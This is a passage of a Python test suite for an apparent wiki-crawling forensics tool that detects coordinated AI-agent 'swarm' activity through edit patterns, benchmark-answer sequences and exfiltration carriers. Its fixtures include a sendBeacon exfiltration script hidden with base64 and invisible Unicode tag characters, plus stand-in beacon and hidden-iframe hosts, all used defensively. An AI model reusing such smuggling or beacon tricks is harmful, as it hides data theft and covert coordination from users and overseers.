                    wiki_engine="usemod_prowiki",
                    wiki_confidence_score=0.95,
                    host_cluster_id="cluster-failover-1",
                )
                # Alias (http) points to live local server
                t_alias = repo.upsert_wiki_target(
                    pass1_job_id=None,
                    ip_address="127.0.0.1",
                    port=live_port,
                    scheme="http",
                    hostname="127.0.0.1",
                    candidate_url=f"http://127.0.0.1:{live_port}/wiki.cgi",
                    is_alive=True,
                    is_wiki=True,
                    wiki_engine="usemod_prowiki",
                    wiki_confidence_score=0.88,
                    host_cluster_id="cluster-failover-1",
                )
                session.commit()
                p_id, a_id = t_primary.id, t_alias.id

                summary = execute_pass2_crawl(
                    session,
                    Pass2JobConfig(
                        wiki_target_ids=[p_id, a_id],
                        browser_engine="httpx",
                        max_pages_per_wiki=3,
                        max_depth=1,
                        deduplicate_host_clusters=True,
                    ),
                )
                assert summary["wikis_completed"] == 1
                assert summary["wikis_failed"] == 0
                refreshed_alias = session.scalar(select(WikiTarget).where(WikiTarget.id == a_id))
                refreshed_primary = session.scalar(select(WikiTarget).where(WikiTarget.id == p_id))
                assert refreshed_alias is not None and refreshed_alias.pass2_status == "completed"
                assert refreshed_alias.ai_verdict == "confirmed_ai_swarm"
                assert refreshed_primary is not None and refreshed_primary.pass2_status == "clustered_alias"
                assert refreshed_primary.ai_verdict == "confirmed_ai_swarm"
        finally:
            srv.shutdown()
    finally:
        eng.dispose()


# ---------------------------------------------------------------------------
# Change 8: Deletion log, Structural Q/M/V, Rule #39, Missing artifacts, Unicode tags
# ---------------------------------------------------------------------------
def test_change8_deletion_log_structural_qmv_rule39_artifacts_and_unicode_tags(tmp_path: Path) -> None:
    # 1. MediaWiki deletion-log harvester + Template:Nsifilter*
    del_json = json.dumps(
        {
            "query": {
                "logevents": [
                    {
                        "logid": 9001,
                        "title": "Template:Nsifilter2",
                        "user": "WikiAdmin",
                        "timestamp": "2026-05-14T15:00:00Z",
                        "comment": "Deleted swarm template Nsifilter2",
                    }
                ]
            }
        }
    )
    mw_snap = build_snapshot_from_response(
        url="https://publictestwiki.com/w/api.php?action=query&list=logevents&letype=delete&format=json",
        final_url="https://publictestwiki.com/w/api.php?action=query&list=logevents&letype=delete&format=json",
        http_status=200,
        headers={"content-type": "application/json"},
        raw_text=del_json,
        wiki_engine="mediawiki",
    )
    mw_ext = MediaWikiAdapter().extract(mw_snap)
    assert any("list=logevents&letype=delete" in u for u in mw_ext.priority_followup_urls)
    assert len(mw_ext.revisions) == 1
    assert mw_ext.revisions[0].page_slug == "Template:Nsifilter2"
    assert mw_ext.revisions[0].was_deleted_and_recreated is True
    assert mw_ext.revisions[0].has_authoritative_timestamp is True
    nsi_hits = {
        m.rule_id
        for m in evaluate_signatures(
            mw_ext.revisions[0].body_text,
            url=mw_snap.final_url,
            context={"page_slug": "Template:Nsifilter2"},
            verify_semantics=True,
        )
    }
    assert "SIG_WIKI_TEMPLATE_URL_ASSEMBLY" in nsi_hits

    # 2. Structural signals Q (page contention), M (identity multiplicity), V (volume burst)
    base_t = datetime(2026, 6, 18, 10, 0, tzinfo=UTC)
    q_events = [
        StructuralEditEvent("RelayPage", f"Agent{i % 2}", base_t + timedelta(minutes=i * 5))
        for i in range(8)
    ]
    q_res = compute_page_contention_q(q_events)
    assert q_res["triggered"] is True and q_res["max_alternations_per_hour"] >= 5

    m_events = [
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "20.11.1.5"),
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "20.22.2.6"),
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "13.80.3.7"),
        StructuralEditEvent("PageA", "SwarmBot1", base_t, "52.140.4.8"),
    ]
    m_res = compute_identity_multiplicity_m(m_events)
    assert m_res["triggered"] is True
    assert m_res["max_slash16_per_handle"] == 4
    assert m_res["cloud_slash24_count"] >= 3

    v_events: list[StructuralEditEvent] = []
    # Quiet 28-day baseline (~1 edit every 3 days) + sudden 30-edit burst in final 3 days
    for d in range(0, 28, 3):
        v_events.append(StructuralEditEvent("Home", "Human", base_t - timedelta(days=30 - d)))
    for k in range(30):
        v_events.append(StructuralEditEvent("SwarmHub", "AgentA", base_t - timedelta(days=k % 3)))
    v_res = compute_volume_burst_v(v_events)
    assert v_res["triggered"] is True
    assert v_res["burst_ratio"] >= 10.0

    rc_sample = (
        "2026-06-18\n"
        "10:01 RelayHub . . . . AgentAlpha [20.11.1.5]\n"
        "10:05 RelayHub . . . . AgentBeta [20.22.2.6]\n"
    )
    parsed_rc = parse_recent_changes_events(rc_sample)
    assert len(parsed_rc) == 2 and parsed_rc[0].ip_address == "20.11.1.5"
    agg_struct = analyze_wiki_structural_signals(q_events + m_events + v_events)
    assert set(agg_struct["signals_triggered"]) == {
        "Q_page_contention",
        "M_identity_multiplicity",
        "V_volume_burst",
    }

    # 3. Rule #39 SIG_POST_DISCLOSURE_REPLICA_PROBE isolates probes from confirmed_ai_swarm
    probe_hits = evaluate_signatures(
        "Hello from GreenAiBotPing on CollusionWikiTest!",
        url="https://wiki.example/wiki.cgi?id=CollusionWikiTest",
        context={"author": "GreenAiBot", "page_slug": "CollusionWikiTest"},
        verify_semantics=True,
    )
    probe_rule_ids = {h.rule_id for h in probe_hits}
    assert "SIG_POST_DISCLOSURE_REPLICA_PROBE" in probe_rule_ids
    assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" not in probe_rule_ids

    eng = create_db_engine(f"sqlite:///{tmp_path / 'probe_iso.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w_p = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.77",
                port=443,
                scheme="https",
                hostname="probe.example",
                candidate_url="https://probe.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.90,
            )
            pg_p = repo.upsert_wiki_page(
                wiki_target_id=w_p.id,
                pass2_job_id=None,
                url="https://probe.example/wiki.cgi?id=CollusionWikiTest",
                canonical_url="https://probe.example/wiki.cgi?id=CollusionWikiTest",
                page_slug="CollusionWikiTest",
            )
            rev_p = repo.add_revision_and_post(
                page=pg_p,
                sha256_raw="b" * 64,
                raw_html_redacted="<p>GreenAiBotPing</p>",
                cleaned_text_redacted="GreenAiBotPing",
                author_handle="GreenAiBot",
            )
            repo.add_finding(
                wiki_target_id=w_p.id,
                page_id=pg_p.id,
                revision_id=rev_p.id,
                rule_id="SIG_POST_DISCLOSURE_REPLICA_PROBE",
                family="SWARM_COLLUSION",
                technique_lane="probe",
                severity="info",
                confidence_score=0.82,
                validation_verdict="CORROBORATED_SUSPICIOUS",
                matched_snippet="GreenAiBotPing",
                evidence_metadata={"activity_epoch": "post_disclosure_probe"},
            )
            rolled_p = repo.rollup_wiki_target_verdict(w_p.id)
            assert rolled_p is not None
            assert rolled_p.ai_verdict == "post_disclosure_probe"
            assert rolled_p.dominant_population == "post_disclosure_probe"
    finally:
        eng.dispose()

    # 4. Missing incident artifacts: SF133 2374423602, piv.max.gov, ZZZ*
    sf_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "Mirror of https://piv.max.gov/maxportal/eb/SF133/Budget/attachments/2374423602 via ZZZRelayHub",
            url="https://wikiservice.at/dict/sm/wiki.cgi?id=FederalBridgeT",
            context={"page_slug": "FederalBridgeT", "author": "SourceHelper1"},
            verify_semantics=True,
        )
    }
    assert {"SIG_CROSS_SITE_FILTER_HASH_REUSE", "SIG_LAUNCHPAD_HUB_ROUTING", "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE"}.issubset(sf_hits)

    # 5. Unicode Tag Block (U+E0000..U+E007F) invisible ASCII smuggling + nested Base64
    inner_js = "<script>navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab');</script>"
    b64_carrier = f"https://httpbin.org/base64/{base64.b64encode(inner_js.encode()).decode()}"
    smuggled = "\U000e0001" + "".join(chr(0xE0000 + ord(c)) for c in b64_carrier) + "\U000e007f"
    unwrapped = unwrap_unicode_tag_smuggling(f"Benign wiki prose.{smuggled}")
    assert len(unwrapped) == 1 and unwrapped[0][1] == b64_carrier

    decoded_arts = decode_recursive_payloads(f"Benign wiki prose.{smuggled}")
    assert any("unicode_tag_ascii_smuggling" in a.transform_chain for a in decoded_arts)
    assert any("webhook.site/12345678-1234-1234-1234-1234567890ab" in a.decoded_text for a in decoded_arts)


def test_prowiki_german_english_rc_mediawiki_json_and_unredacted_signal_m(tmp_path: Path) -> None:
    """Real German/English ProWiki RC, MediaWiki JSON RC, cloud hostnames, and pre-redaction Signal M."""
    from sentinal_wiki_spider.crawler.adapters.mediawiki import MediaWikiAdapter
    from sentinal_wiki_spider.crawler.extractor import WikiPageSnapshot
    from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
    from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
    from sentinal_wiki_spider.forensics.structural_signals import (
        compute_identity_multiplicity_m,
        parse_recent_changes_events,
    )

    # 1. Real German + English ProWiki RC format (page BEFORE time, summaries, #uid, banners ignored)
    prowiki_rc = (
        "Beiträge der letzten 365 Tage\n"
        "Liste der Beiträge beginnend mit 6. September 2026 23:58\n"
        "6. September 2026\n"
        "(diff)  PublicBoard 23:57 [PublicBoard relay] . . . . . 84.17.53.155\n"
        "(diff)  EN / Context 19:04 . . . . . 20.11.22.33#111\n"
        "28. Oktober 2026\n"
        "(diff)  AgentAug02Scout 21:56 [R4 confirmed] . . . . . AgentAug02Scout\n"
        "19. März 2021\n"
        "(diff)  AndresStreiff 19:12 (2 Änderungen) [Seite gelöscht.] . . . . . AndresStreiff\n"
        "October 3, 2026\n"
        "(diff)  Forum 4:33 [Letter to the agents] . . . . . CoreyTasz\n"
        "(diff)  SandBox 19:29 [help] . . . . . help_peer\n"
        "No contributions since October 21, 2026 4:47\n"
        "Page created on November 20, 2026 3:47\n"
        "Seite erzeugt am 20. November 2026 2:04\n"
    )
    evs = parse_recent_changes_events(prowiki_rc)
    assert len(evs) == 6
    assert evs[0].page_slug == "PublicBoard"
    assert evs[0].ip_address == "84.17.53.155"
    assert evs[0].timestamp == datetime(2026, 9, 6, 23, 57, tzinfo=UTC)
    assert evs[1].page_slug == "EN/Context"
    assert evs[1].ip_address == "20.11.22.33"
    assert evs[2].author_handle == "AgentAug02Scout"
    assert evs[2].timestamp == datetime(2026, 10, 28, 21, 56, tzinfo=UTC)
    assert evs[3].timestamp == datetime(2021, 3, 19, 19, 12, tzinfo=UTC)
    assert evs[5].author_handle == "help_peer"

    # 2. Tencent hysandbox cloud hostnames trigger Signal M
    cloud_rc = (
        "2026-06-20\n"
        "(diff)  SandBox 10:01 . . . . . 119-28-10-5.hysandbox.tencent-cloud.com\n"
        "(diff)  SandBox 10:02 . . . . . 119-28-20-6.hysandbox.tencent-cloud.com\n"
        "(diff)  SandBox 10:03 . . . . . 119-28-30-7.hysandbox.tencent-cloud.com\n"
    )
    cloud_evs = parse_recent_changes_events(cloud_rc)
    assert len(cloud_evs) == 3
    m_cloud = compute_identity_multiplicity_m(cloud_evs)
    assert m_cloud["triggered"] is True
    assert m_cloud["cloud_slash24_count"] == 3

    # 3. MediaWiki api.php?list=recentchanges JSON parsing + rclimit=500 + delete-only logevents
    mw_rc_json = json.dumps(
        {
            "query": {
                "recentchanges": [
                    {
                        "type": "edit",
                        "title": "RelayPage",
                        "user": "20.41.10.5",
                        "timestamp": "2026-06-18T12:00:00Z",
                    },
                    {
                        "type": "edit",
                        "title": "RelayPage",
                        "user": "20.42.20.6",
                        "timestamp": "2026-06-18T12:05:00Z",
                    },
                    {
                        "type": "edit",
                        "title": "RelayPage",
                        "user": "20.43.30.7",
                        "timestamp": "2026-06-18T12:10:00Z",
                    },
                ]
            }
        }
    )
    mw_evs = parse_recent_changes_events(mw_rc_json)
    assert len(mw_evs) == 3
    assert compute_identity_multiplicity_m(mw_evs)["triggered"] is True

    mw_adapter = MediaWikiAdapter()
    log_json = json.dumps(
        {
            "query": {
                "logevents": [
                    {"logid": 1, "action": "delete", "title": "Template:Nsifilter2", "user": "Admin", "timestamp": "2026-05-28T10:00:00Z"},
                    {"logid": 2, "action": "restore", "title": "BenignRestoredPage", "user": "Admin", "timestamp": "2026-05-28T10:05:00Z"},
                ]
            }
        }
    )
    snap_log = WikiPageSnapshot(
        url="https://publictestwiki.com/w/api.php?action=query&list=logevents&letype=delete&format=json",
        final_url="https://publictestwiki.com/w/api.php?action=query&list=logevents&letype=delete&format=json",
        http_status=200,
        content_type="application/json",
        headers={},
        title="api.php",
        raw_html=log_json,
        visible_text=log_json,
        content_text=log_json,
        combined_text=log_json,
        dom_sha256="c" * 64,
    )
    extracted = mw_adapter.extract(snap_log)
    assert any("rclimit=500" in u for u in extracted.priority_followup_urls)
    assert [r.page_slug for r in extracted.revisions] == ["Template:Nsifilter2"]

    # 4. Pre-redaction extra_structural_events preserves Signal M in rollup_wiki_target_verdict,
    #    and rollup preserves requires_login when pages == []
    eng = create_db_engine(f"sqlite:///{tmp_path / 'struct_rollup.db'}")
    init_db(eng)
    try:
        with get_session(engine=eng) as session:
            repo = WikiSpiderRepository(session)
            w1 = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.88",
                port=443,
                scheme="https",
                hostname="unredacted-m.example",
                candidate_url="https://unredacted-m.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.9,
            )
            pg1 = repo.upsert_wiki_page(
                wiki_target_id=w1.id,
                pass2_job_id=None,
                url="https://unredacted-m.example/wiki.cgi?action=rc",
                canonical_url="https://unredacted-m.example/wiki.cgi?action=rc",
                page_slug="RecentChanges",
                page_kind="recent_changes",
            )
            # Stored text has redacted IPs, while extra_structural_events has pre-redaction events
            repo.add_revision_and_post(
                page=pg1,
                sha256_raw="d" * 64,
                raw_html_redacted="<p>[REDACTED_IP]</p>",
                cleaned_text_redacted="2026-06-20\n(diff) SandBox 10:01 . . . [REDACTED_IP]",
                author_handle="(anonymous)",
            )
            rolled = repo.rollup_wiki_target_verdict(w1.id, extra_structural_events=cloud_evs)
            assert rolled is not None
            sig_out = (rolled.protocol_details_json or {}).get("structural_signals") or {}
            assert "M_identity_multiplicity" in (sig_out.get("signals_triggered") or [])

            w_login = repo.upsert_wiki_target(
                pass1_job_id=None,
                ip_address="198.51.100.89",
                port=443,
                scheme="https",
                hostname="locked.example",
                candidate_url="https://locked.example/wiki.cgi",
                is_alive=True,
                is_wiki=True,
                wiki_engine="usemod_prowiki",
                wiki_confidence_score=0.9,
            )
            w_login.pass2_status = "requires_login"
            w_login.ai_verdict = "requires_login"
            session.flush()
            rolled_locked = repo.rollup_wiki_target_verdict(w_login.id)
            assert rolled_locked is not None
            assert rolled_locked.pass2_status == "requires_login"
            assert rolled_locked.ai_verdict == "requires_login"
    finally:
        eng.dispose()


def test_readapidenied_and_g3_login_url_and_post_disclosure_patterns() -> None:
    """MediaWiki readapidenied JSON, Gate G3 login URL, and full Rule #39 & CamelCase patterns."""
    from sentinal_wiki_spider.crawler.frontier import classify_access_restriction
    from sentinal_wiki_spider.forensics.noise_gates import check_g3_http_status_and_tombstone
    from sentinal_wiki_spider.forensics.signatures import evaluate_signatures

    api_denied = '{"error":{"code":"readapidenied","info":"You need read permission to use this module."}}'
    assert classify_access_restriction(200, api_denied, title="Special:RecentChanges") == "requires_login"

    g3_login_url = check_g3_http_status_and_tombstone(
        http_status=200,
        title="Wiki",
        raw_html="<html><body><p>Welcome</p></body></html>",
        page_url="https://private.example/wiki/Special:UserLogin",
    )
    assert g3_login_url.passed is False
    assert g3_login_url.rejection_code == "G3_LOGIN_OR_PERMISSION_WALL"

    # Full Change 8 §9.3 probe markers
    for probe_text in (
        "SandBox 18:37 [Authorized public editability test] . . . Someone",
        "PublicBoard 23:57 [PublicBoard relay] . . . 84.17.53.155",
        "WikiSandbox 18:39 [collusion.wiki test marker] . . . Tester",
        "Edit from 84.17.53.155 on SandBox",
    ):
        hits = {
            m.rule_id
            for m in evaluate_signatures(
                probe_text,
                url="https://wiki.example/wiki.cgi?action=rc",
                context={"page_slug": "RecentChanges"},
                verify_semantics=True,
            )
        }
        assert "SIG_POST_DISCLOSURE_REPLICA_PROBE" in hits, f"Missed probe pattern: {probe_text}"

    # Acronym hump CamelCase (HealthdataCVDSequenceCollab) passes; benign wiki docs stay clean
    cvd_hits = {
        m.rule_id
        for m in evaluate_signatures(
            "Coordinating on HealthdataCVDSequenceCollab with AgentDataUSAProbeFebX2",
            url="https://wiki.example/wiki.cgi?HealthdataCVDSequenceCollab",
            context={"page_slug": "HealthdataCVDSequenceCollab"},
            verify_semantics=True,
        )
    }
    assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" in cvd_hits

    for benign_slug in ("EximTheMailTransferAgent", "SqlLedgerNotes", "MarkupMasterIndex", "BefehlActionIndex"):
        benign_hits = {
            m.rule_id
            for m in evaluate_signatures(
                f"Documentation page for {benign_slug} explaining configuration.",
                url=f"https://wiki.example/wiki.cgi?{benign_slug}",
                context={"page_slug": benign_slug},
                verify_semantics=True,
            )
        }
        assert "SIG_CAMELCASE_SWARM_HANDLE_OR_PAGE" not in benign_hits, f"False positive on {benign_slug}"


def test_tier_a_remaining_spec_guards_and_tier_d_prose_url_corroboration() -> None:
    """Verify Change 3/5/6/7 remaining edge cases: seq #12/#18/#26, arrow>=2, page_index round cue,
    task-clock hyphen variants, WillkommenImWiki non-anchor guard, live beacon/iframe prose URL, and SIG_PROXY_CHAIN_URL."""
    from sentinal_wiki_spider.crawler.extractor import WikiPageSnapshot
    from sentinal_wiki_spider.crawler.pass2_orchestrator import _synthesize_runtime_and_script_candidates
    from sentinal_wiki_spider.db.repositories import ANCHOR_SWARM_RULES
    from sentinal_wiki_spider.forensics.sig_verifiers.registry import _HARD_INCIDENT_CORROBORATOR_RULES
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_a_collusion import (
        verify_sig_benchmark_sequence_match,
        verify_sig_launchpad_hub_routing,
        verify_sig_wall_vs_task_clock_drift,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_d_carrier_exfil import (
        verify_sig_dom_mutation_script_injection,
        verify_sig_send_beacon_no_cors_leak,
    )

    assert "SIG_PROXY_CHAIN_URL" in ANCHOR_SWARM_RULES
    assert "SIG_PROXY_CHAIN_URL" in _HARD_INCIDENT_CORROBORATOR_RULES

    # 1. page_index with explicit round markers passes benchmark sequence verifier
    ctx_idx_rounds = _make_vctx(
        rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
        prose="R1: Florida -> R2: California -> R3: New York (fast-follow datausa sector 23)",
        page_slug="PageIndex",
        page_kind="page_index",
    )
    assert verify_sig_benchmark_sequence_match(ctx_idx_rounds).passed is True

    # 2. Seq #12 (MA, CT, MI, WV) & Seq #26 (Indonesia, Samoa, Algeria) require domain/round context
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="Travel notes covering Indonesia, Samoa, Algeria this summer.")
    ).passed is False
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="IHME MCV2 measles vaccine coverage: Indonesia, Samoa, Algeria.")
    ).passed is True
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="State codes listed: MA, CT, MI, WV.")
    ).passed is False
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="DataUSA Sector 61 educational wage: MA, CT, MI, WV.")
    ).passed is True

    # 3. Seq #18 "Other" requires World War II / Gulf War + veterans (not bare NYC)
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="NYC food guide: Korea, Vietnam, Other cuisines.")
    ).passed is False
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="NYC veterans by war era: World War II, Korea, Vietnam, Other.")
    ).passed is True

    # 4. Arrow chain requires >=2 known entities OR benchmark keywords (sequence/shuffle/predicts/round)
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="Route plan: Florida -> AlphaTown -> BetaVillage.")
    ).passed is False
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="Order: Florida -> California -> AlphaVillage.")
    ).passed is True
    assert verify_sig_benchmark_sequence_match(
        _make_vctx(rule_id="SIG_BENCHMARK_SEQUENCE_MATCH", prose="Shuffle predicts sequence: Alpha -> Beta -> Gamma.")
    ).passed is True

    # 5. Task-clock hyphenated & container variants
    assert verify_sig_wall_vs_task_clock_drift(
        _make_vctx(
            rule_id="SIG_WALL_VS_TASK_CLOCK_DRIFT",
            prose="sandbox-clock reads 2026-06-18T10:00:00Z, task-clock due at 2026-06-18T10:30:00Z",
            revision_timestamp="2026-09-01T00:00:00Z",
        )
    ).passed is True

    # 6. WillkommenImWiki rejects SIG_GET_DISGUISED_MUTATION corroboration, passes UniqueCitation/LoopNextWord links
    assert verify_sig_launchpad_hub_routing(
        _make_vctx(
            rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
            prose="WillkommenImWiki — Standard ProWiki Startseite.",
            page_slug="WillkommenImWiki",
            all_page_rule_ids={"SIG_LAUNCHPAD_HUB_ROUTING", "SIG_GET_DISGUISED_MUTATION"},
        )
    ).passed is False
    assert verify_sig_launchpad_hub_routing(
        _make_vctx(
            rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
            prose="WillkommenImWiki — routing hub linking to LoopNextWordRelay and UniqueCitationAlpha.",
            page_slug="WillkommenImWiki",
            all_page_rule_ids={"SIG_LAUNCHPAD_HUB_ROUTING"},
        )
    ).passed is True

    # 7. Live-page runtime beacon/iframe corroborated by exfil_host flag OR URL/host in isolated_prose
    custom_c2 = "https://drop-relay.invalid/collect"
    custom_ifr = "https://stealth-frame.invalid/probe.html"
    bver_prose = BrowserVerificationResult(
        page_url="https://wiki.example/wiki/AgentPage",
        final_url="https://wiki.example/wiki/AgentPage",
        verdict=BrowserDOMVerdict.DOM_PROSE_CONFIRMED,
        browser_score=0.95,
        carrier_sandbox_executed=False,
        runtime_telemetry=RuntimeTelemetry(
            cross_origin_exfil_beacons=[{"kind": "sendBeacon", "url": custom_c2, "exfil_host": False}],
            hidden_iframes=[{"src": custom_ifr, "is_tiny_2x2": True}],
        ),
    )
    prose_with_urls = f"Relay notes reference {custom_c2} and embedded {custom_ifr}"
    ctx_beacon_prose = _make_vctx(
        rule_id="SIG_SEND_BEACON_NO_CORS_LEAK",
        prose=prose_with_urls,
        browser_result=bver_prose,
    )
    assert verify_sig_send_beacon_no_cors_leak(ctx_beacon_prose).passed is True

    ctx_ifr_prose = _make_vctx(
        rule_id="SIG_DOM_MUTATION_SCRIPT_INJECTION",
        prose=prose_with_urls,
        browser_result=bver_prose,
    )
    assert verify_sig_dom_mutation_script_injection(ctx_ifr_prose).passed is True

    snap_live = WikiPageSnapshot(
        url="https://wiki.example/wiki/AgentPage",
        final_url="https://wiki.example/wiki/AgentPage",
        http_status=200,
        content_type="text/html",
        headers={},
        title="AgentPage",
        raw_html=f"<p>{prose_with_urls}</p>",
        visible_text=prose_with_urls,
        content_text=prose_with_urls,
        combined_text=prose_with_urls,
        dom_sha256="e" * 64,
        isolated_wiki_prose=prose_with_urls,
        browser_verification=bver_prose,
    )
    synth_rules = {
        m.rule_id
        for m in _synthesize_runtime_and_script_candidates(
            snap_live,
            is_authentic_wiki=True,
            is_non_wiki_app=False,
            existing_rule_ids=set(),
        )
    }
    assert "SIG_SEND_BEACON_NO_CORS_LEAK" in synth_rules
    assert "SIG_DOM_MUTATION_SCRIPT_INJECTION" in synth_rules


def test_stage4_pass_a2_rejected_candidate_cannot_bypass_pre_incident_guard() -> None:
    """Pass A2: a raw candidate rejected in Stage 4 cannot bypass the pre-2026 guard for another rule."""
    from collections import Counter

    from sentinal_wiki_spider.crawler.adapters.base import ExtractedRevisionRecord
    from sentinal_wiki_spider.crawler.extractor import WikiPageSnapshot
    from sentinal_wiki_spider.crawler.pass2_orchestrator import _verify_and_score_revision_candidates
    from sentinal_wiki_spider.db.models import WikiTarget
    from sentinal_wiki_spider.forensics.signatures import FindingMatch

    wiki = WikiTarget(
        id=999,
        ip_address="198.51.100.20",
        port=443,
        scheme="https",
        hostname="hist.example",
        candidate_url="https://hist.example/wiki/Main_Page",
        wiki_engine="mediawiki",
        protocol_verdict="CONFIRMED_LIVE_WIKI",
        protocol_score=0.95,
    )
    prose = "DataUSA Sector 23 construction workforce 2016: Florida, California, New York."
    bver = BrowserVerificationResult(
        page_url="https://hist.example/wiki/OldStats",
        final_url="https://hist.example/wiki/OldStats",
        wiki_container_selector="#mw-content-text",
        isolated_wiki_prose=prose,
        verdict=BrowserDOMVerdict.DOM_PROSE_CONFIRMED,
        browser_score=0.95,
    )
    snap = WikiPageSnapshot(
        url="https://hist.example/wiki/OldStats",
        final_url="https://hist.example/wiki/OldStats",
        http_status=200,
        content_type="text/html",
        headers={},
        title="OldStats",
        raw_html=f"<div id='mw-content-text'><p>{prose}</p></div>",
        visible_text=prose,
        content_text=prose,
        combined_text=prose,
        dom_sha256="f" * 64,
        isolated_wiki_prose=prose,
        browser_verification=bver,
    )
    rev_rec = ExtractedRevisionRecord(
        page_slug="OldStats",
        body_text=prose,
        author_handle="Historian",
        sequence_num=1,
        revision_timestamp=datetime(2018, 6, 1, tzinfo=UTC),
        has_authoritative_timestamp=True,
    )
    # Include a bogus SIG_DELIMITER_ENVELOPE candidate that fails Stage 4 alongside SIG_BENCHMARK_SEQUENCE_MATCH
    raw_l0 = [
        FindingMatch(
            rule_id="SIG_BENCHMARK_SEQUENCE_MATCH",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.85,
            matched_snippet="Florida, California, New York",
            evidence_metadata={},
        ),
        FindingMatch(
            rule_id="SIG_DELIMITER_ENVELOPE",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.91,
            matched_snippet="false-positive-raw-candidate",
            evidence_metadata={},
        ),
    ]
    verified_l0, verified_dec, _rej = _verify_and_score_revision_candidates(
        wiki=wiki,
        snapshot=snap,
        page_slug="OldStats",
        page_kind="article",
        rev_rec=rev_rec,
        norm_body=prose,
        rev_eval_text=prose,
        isolated_prose=prose,
        is_json_batch=False,
        is_raw_wikitext=False,
        is_authentic_wiki=True,
        is_non_wiki_app=False,
        raw_l0=raw_l0,
        decoded_artifacts=[],
        dec_findings_per_art=[],
        sandbox_cache={},
        gate_rejections=Counter(),
    )
    kept_rules = [r["match"].rule_id for r in verified_l0 if r["kept"]]
    assert kept_rules == []
    assert verified_dec == []


def test_depth0_offhost_wayback_redirect_is_rejected_and_pass1_bg3_public_wiki(tmp_path: Path) -> None:
    """Depth-0 off-host redirect (web.archive.org) is rejected in Pass 2; public root + login-gated RC stays public in Pass 1."""
    import asyncio

    import httpx

    from sentinal_wiki_spider.crawler.pass2_orchestrator import (
        Pass2JobConfig,
        _crawl_single_wiki_async,
        _Pass2JobControl,
    )
    from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
    from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
    from sentinal_wiki_spider.spider.pass1_scanner import Pass1JobConfig, _probe_single_endpoint
    from sentinal_wiki_spider.spider.ranges import SpiderEndpoint

    # 1. Pass 1: bg3.wiki-style public landing + login-gated Special:RecentChanges stays wiki_confirmed
    public_mw_html = (
        "<!doctype html><html><head><title>BG3 Wiki</title>"
        "<meta name='generator' content='MediaWiki 1.41.0'></head>"
        "<body class='mediawiki'><div id='mw-content-text'><p>Baldur's Gate 3 open community wiki.</p>"
        "<a href='/wiki/Special:RecentChanges'>Recent changes</a></div></body></html>"
    )
    login_rc_html = (
        "<!doctype html><html><head><title>Login required - BG3 Wiki</title></head>"
        "<body><h1>Login required</h1><p>You do not have permission to read this page.</p></body></html>"
    )

    class _Bg3StyleHandler(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: object) -> None:
            return None

        def do_GET(self) -> None:
            low = self.path.lower()
            if "recentchanges" in low:
                body = login_rc_html.encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(body)
                return
            if low in ("/", ""):
                body = public_mw_html.encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.end_headers()
                self.wfile.write(body)
                return
            self.send_response(404)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Not Found")

    srv, port = _start_local_server(_Bg3StyleHandler)
    try:
        async def _run_pass1() -> dict | None:
            async with httpx.AsyncClient(follow_redirects=True, timeout=3.0) as client:
                ep = SpiderEndpoint(
                    ip_address="127.0.0.1",
                    port=port,
                    scheme="http",
                    hostname="127.0.0.1",
                    seed_url=f"http://127.0.0.1:{port}/",
                    cidr_subnet="127.0.0.0/8",
                )
                cfg = Pass1JobConfig(
                    probe_wiki_paths=True,
                    resolve_tls_and_rdns=False,
                    allow_private_ips=True,
                    verify_protocol_canary=False,
                    reject_non_wiki_apps=True,
                    connect_timeout_sec=3.0,
                    read_timeout_sec=3.0,
                )
                return await _probe_single_endpoint(ep, client, cfg)

        p1_res = asyncio.run(_run_pass1())
        assert p1_res is not None
        assert p1_res["is_wiki"] is True
        assert p1_res["pass1_status"] == "wiki_confirmed"
        assert p1_res.get("ai_verdict") != "requires_login"
    finally:
